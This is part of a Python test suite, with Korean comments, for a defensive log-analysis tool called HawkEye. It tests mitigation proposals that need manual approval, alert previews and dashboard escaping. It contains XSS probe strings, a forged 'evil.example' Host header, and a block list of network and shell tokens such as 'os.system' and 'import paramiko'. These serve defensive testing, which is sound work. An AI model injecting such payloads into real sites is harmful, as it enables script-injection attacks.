    def test_json_output_includes_mitigations(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            target = Path(tmp) / "result.json"
            result = cli(str(SPRAY), "--json", str(target), "--no-color")
            self.assertEqual(result.returncode, 2, result.stderr)
            data = json.loads(target.read_text(encoding="utf-8"))
            self.assertIn("mitigations", data)
            self.assertGreaterEqual(data["mitigations"]["total"], 1)


# ---------------------------------------------------------------------------
# 8) 웹 대시보드 API · UI
# ---------------------------------------------------------------------------
class MitigationApiTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        stack = contextlib.ExitStack()
        cls.server, cls.port = stack.enter_context(
            running_server(sample_dir=SAMPLES, default_source=SPRAY)
        )
        cls.addClassCleanup(stack.close)

    def setUp(self) -> None:
        request_json(self.port, "POST", "/api/mitigations/reset", {})

    def test_get_mitigations(self) -> None:
        status, _, data = request_json(self.port, "GET", "/api/mitigations")
        self.assertEqual(status, 200)
        self.assertTrue(data["ok"])
        self.assertGreaterEqual(data["count"], 2)
        self.assertTrue(data["source"].endswith("attack_spray.log"))
        self.assertEqual(data["notice"], MANUAL_APPROVAL_NOTICE)
        self.assertIn("summary", data)

    def test_proposals_carry_commands(self) -> None:
        _, _, data = request_json(self.port, "GET", "/api/mitigations")
        proposal = data["proposals"][0]
        self.assertTrue(proposal["commands"])
        self.assertIn("command", proposal["commands"][0])
        self.assertIn("tool", proposal["commands"][0])

    def test_decide_approve(self) -> None:
        _, _, data = request_json(self.port, "GET", "/api/mitigations")
        proposal_id = data["proposals"][0]["id"]
        status, _, result = request_json(
            self.port, "POST", "/api/mitigations/decide",
            {"id": proposal_id, "decision": "approve", "note": "운영팀 승인"},
        )
        self.assertEqual(status, 200)
        self.assertEqual(result["summary"]["approved"], 1)
        self.assertEqual(result["decided"]["status"], STATUS_APPROVED)
        self.assertIn("ufw deny", result["script"])
        self.assertEqual(result["audit"][-1]["note"], "운영팀 승인")

    def test_decide_dismiss(self) -> None:
        _, _, data = request_json(self.port, "GET", "/api/mitigations")
        proposal_id = data["proposals"][1]["id"]
        status, _, result = request_json(
            self.port, "POST", "/api/mitigations/decide",
            {"id": proposal_id, "decision": "dismiss"},
        )
        self.assertEqual(status, 200)
        self.assertEqual(result["summary"]["dismissed"], 1)

    def test_decide_unknown_id_returns_400(self) -> None:
        status, _, data = request_json(
            self.port, "POST", "/api/mitigations/decide",
            {"id": "MIT-DEADBEEF", "decision": "approve"},
        )
        self.assertEqual(status, 400)
        self.assertFalse(data["ok"])
        self.assertIn("알 수 없는", data["error"])

    def test_decide_invalid_decision_returns_400(self) -> None:
        _, _, listing = request_json(self.port, "GET", "/api/mitigations")
        status, _, data = request_json(
            self.port, "POST", "/api/mitigations/decide",
            {"id": listing["proposals"][0]["id"], "decision": "delete"},
        )
        self.assertEqual(status, 400)
        self.assertIn("approve", data["error"])

    def test_decide_missing_id_returns_400(self) -> None:
        status, _, _ = request_json(
            self.port, "POST", "/api/mitigations/decide", {"decision": "approve"}
        )
        self.assertEqual(status, 400)

    def test_decide_invalid_note_returns_400(self) -> None:
        _, _, listing = request_json(self.port, "GET", "/api/mitigations")
        status, _, _ = request_json(
            self.port, "POST", "/api/mitigations/decide",
            {"id": listing["proposals"][0]["id"], "decision": "approve", "note": 5},
        )
        self.assertEqual(status, 400)

    def test_reset_clears_decisions(self) -> None:
        _, _, listing = request_json(self.port, "GET", "/api/mitigations")
        request_json(
            self.port, "POST", "/api/mitigations/decide",
            {"id": listing["proposals"][0]["id"], "decision": "approve"},
        )
        status, _, result = request_json(self.port, "POST", "/api/mitigations/reset", {})
        self.assertEqual(status, 200)
        self.assertTrue(result["reset"])
        self.assertEqual(result["summary"]["approved"], 0)
        self.assertEqual(result["summary"]["pending"], result["count"])

    def test_alert_preview_defaults_to_slack(self) -> None:
        status, _, data = request_json(self.port, "GET", "/api/alerts/preview")
        self.assertEqual(status, 200)
        self.assertEqual(data["channel"], "slack")
        self.assertEqual(data["format"], "json")
        self.assertIn("blocks", json.loads(data["payload"]))

    def test_alert_preview_discord_and_email(self) -> None:
        status, _, data = request_json(self.port, "GET", "/api/alerts/preview?channel=discord")
        self.assertEqual(status, 200)
        self.assertIn("embeds", json.loads(data["payload"]))
        status, _, data = request_json(self.port, "GET", "/api/alerts/preview?channel=email")
        self.assertEqual(status, 200)
        self.assertEqual(data["format"], "text")
        self.assertIn("제목: [HawkEye]", data["payload"])

    def test_alert_preview_rejects_unknown_channel(self) -> None:
        status, _, data = request_json(self.port, "GET", "/api/alerts/preview?channel=teams")
        self.assertEqual(status, 400)
        self.assertIn("지원하지 않는", data["error"])

    def test_page_shows_mitigation_tab_and_banner(self) -> None:
        status, _, body = request(self.port, "GET", "/")
        page = body.decode("utf-8")
        self.assertEqual(status, 200)
        self.assertIn('data-mode="mitigate"', page)
        self.assertIn("차단 권고 · 알림", page)
        self.assertIn("수동 승인 원칙", page)
        self.assertIn("승인 버튼을 눌러도 서버 명령을 자동 실행하지 않으며", page)
        self.assertIn("ufw deny from 203.0.113.77", page)
        self.assertIn('id="mitigation-script"', page)
        self.assertIn('id="alert-channel"', page)

    def test_page_renders_approve_and_dismiss_buttons(self) -> None:
        _, _, body = request(self.port, "GET", "/")
        page = body.decode("utf-8")
        self.assertIn('data-decision="approve"', page)
        self.assertIn('data-decision="dismiss"', page)
        self.assertIn('id="mitigation-cards"', page)

    def test_csp_is_unchanged(self) -> None:
        _, response, _ = request(self.port, "GET", "/")
        csp = response.getheader("Content-Security-Policy") or ""
        self.assertIn("default-src 'none'", csp)
        self.assertIn("connect-src 'self'", csp)

    def test_host_header_is_checked(self) -> None:
        status, _, _ = request(
            self.port, "GET", "/api/mitigations", headers={"Host": "evil.example"}
        )
        self.assertEqual(status, 403)
        status, _, _ = request(
            self.port, "GET", "/api/alerts/preview?channel=slack",
            headers={"Host": "evil.example"},
        )
        self.assertEqual(status, 403)

    def test_unsupported_method_is_405(self) -> None:
        status, _, _ = request(self.port, "DELETE", "/api/mitigations")
        self.assertEqual(status, 405)

    def test_empty_body_decide_returns_400(self) -> None:
        status, _, _ = request(self.port, "POST", "/api/mitigations/decide")
        self.assertEqual(status, 400)

    def test_state_includes_mitigations(self) -> None:
        status, _, data = request_json(self.port, "GET", "/api/state")
        self.assertEqual(status, 200)
        self.assertIn("mitigations", data)
        self.assertIn("summary", data["mitigations"])


class MitigationXssTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        stack = contextlib.ExitStack()
        cls.server, cls.port = stack.enter_context(
            running_server(sample_dir=SAMPLES, default_source=SPRAY)
        )
        cls.addClassCleanup(stack.close)

    def test_note_is_escaped_in_page_and_boot(self) -> None:
        _, _, listing = request_json(self.port, "GET", "/api/mitigations")
        request_json(
            self.port, "POST", "/api/mitigations/decide",
            {"id": listing["proposals"][0]["id"], "decision": "approve",
             "note": "<script>alert(1)</script>"},
        )
        _, _, body = request(self.port, "GET", "/")
        page = body.decode("utf-8")
        self.assertNotIn("<script>alert(1)</script>", page)
        self.assertNotIn("<script>alert(1)", page)
        request_json(self.port, "POST", "/api/mitigations/reset", {})

    def test_unknown_id_error_is_escaped(self) -> None:
        _, _, data = request_json(
            self.port, "POST", "/api/mitigations/decide",
            {"id": "<script>alert(1)</script>", "decision": "approve"},
        )
        self.assertIn("<script>", data["error"])  # JSON 은 원문, 화면에서는 textContent 로만 쓴다
        _, _, body = request(self.port, "GET", "/")
        self.assertNotIn("<script>alert(1)</script>", body.decode("utf-8"))


class MitigationAnalysisSwitchTest(unittest.TestCase):
    """분석 대상이 바뀌면 권고 대기열도 그 분석으로 바뀐다."""

    @classmethod
    def setUpClass(cls) -> None:
        stack = contextlib.ExitStack()
        cls.server, cls.port = stack.enter_context(
            running_server(sample_dir=SAMPLES, default_source=SPRAY)
        )
        cls.addClassCleanup(stack.close)

    def test_phishing_analysis_switches_tickets(self) -> None:
        request_json(self.port, "POST", "/api/analyze-phishing",
                     {"sample": "phishing_attack.eml"})
        status, _, data = request_json(self.port, "GET", "/api/mitigations")
        self.assertEqual(status, 200)
        kinds = {item["kind"] for item in data["proposals"]}
        self.assertIn(KIND_QUARANTINE_MAIL, kinds)
        self.assertEqual(data["summary"]["approved"], 0)

    def test_new_analysis_clears_previous_decisions(self) -> None:
        _, _, listing = request_json(self.port, "GET", "/api/mitigations")
        request_json(
            self.port, "POST", "/api/mitigations/decide",
            {"id": listing["proposals"][0]["id"], "decision": "approve"},
        )
        request_json(self.port, "POST", "/api/analyze", {"sample": "normal.log"})
        _, _, data = request_json(self.port, "GET", "/api/mitigations")
        self.assertEqual(data["count"], 0)
        self.assertEqual(data["summary"]["approved"], 0)
        self.assertIn("차단 권고가 없습니다", data["note"])

    def test_exposure_analysis_offers_port_tickets(self) -> None:
        request_json(self.port, "POST", "/api/analyze-exposure",
                     {"sample": "exposure_open_ports.txt"})
        _, _, data = request_json(self.port, "GET", "/api/mitigations")
        kinds = {item["kind"] for item in data["proposals"]}
        self.assertIn(KIND_CLOSE_PORT, kinds)


class MitigationEmptyServerTest(unittest.TestCase):
    def test_server_without_analysis_reports_empty_state(self) -> None:
        with running_server(sample_dir=SAMPLES) as (_, port):
            # 기본 첫 화면(normal.log)은 안전이라 권고가 비어 있다.
            status, _, data = request_json(port, "GET", "/api/mitigations")
            self.assertEqual(status, 200)
            self.assertTrue(data["ok"])
            self.assertEqual(data["count"], 0)
            self.assertEqual(data["proposals"], [])


# ---------------------------------------------------------------------------
# 9) 설계 제약
# ---------------------------------------------------------------------------
class Step6ConstraintTest(unittest.TestCase):
    FORBIDDEN = (
        "import socket", "import urllib", "import http.client", "import requests",
        "import ftplib", "import smtplib", "import telnetlib", "import paramiko",
        "import asyncio", "subprocess.", "os.system", "socket.socket", "os.popen",
    )

    def test_version_is_1_5_0(self) -> None:
        self.assertEqual(__version__, "1.5.0")

    def test_response_module_has_no_network_or_shell_code(self) -> None:
        source = (PROJECT_ROOT / "hawkeye" / "response.py").read_text(encoding="utf-8")
        for token in self.FORBIDDEN:
            self.assertNotIn(token, source, f"response.py 에 금지된 토큰 '{token}'")

    def test_whole_package_has_no_network_or_shell_code(self) -> None:
        for path in (PROJECT_ROOT / "hawkeye").glob("*.py"):
            source = path.read_text(encoding="utf-8")
            for token in self.FORBIDDEN:
                self.assertNotIn(token, source, f"{path.name} 에 금지된 토큰 '{token}'")

    def test_response_module_exports_public_api(self) -> None:
        import hawkeye

        for name in ("build_mitigations", "format_alert_payload", "MitigationQueue",
                     "MitigationProposal", "MitigationError", "normalize_ip"):
            self.assertIn(name, hawkeye.__all__)
            self.assertTrue(hasattr(hawkeye, name))

    def test_readme_documents_step6(self) -> None:
        readme = (PROJECT_ROOT / "README.md").read_text(encoding="utf-8")
        for needle in ("6단계", "차단 권고", "--mitigate", "--alert-format", "수동 승인"):
            self.assertIn(needle, readme)

    def test_static_dashboard_snapshot_has_mitigation_tab(self) -> None:
        page = (PROJECT_ROOT / "dashboard.html").read_text(encoding="utf-8")
        self.assertIn('data-mode="mitigate"', page)
        self.assertIn("차단 권고 · 알림", page)

    def test_page_script_ids_exist(self) -> None:
        with running_server(sample_dir=SAMPLES, default_source=SPRAY) as (_, port):
            _, _, body = request(port, "GET", "/")
        page = body.decode("utf-8")
        page_ids = set(re.findall(r'id="([^"]+)"', page))
        script_ids = set(re.findall(r"\$\('([A-Za-z0-9_-]+)'\)", page))
        script_ids |= set(re.findall(r"getElementById\('([A-Za-z0-9_-]+)'\)", page))
        self.assertIn("mitigation-cards", script_ids)
        self.assertEqual(sorted(script_ids - page_ids), [])


if __name__ == "__main__":
    unittest.main(verbosity=2)
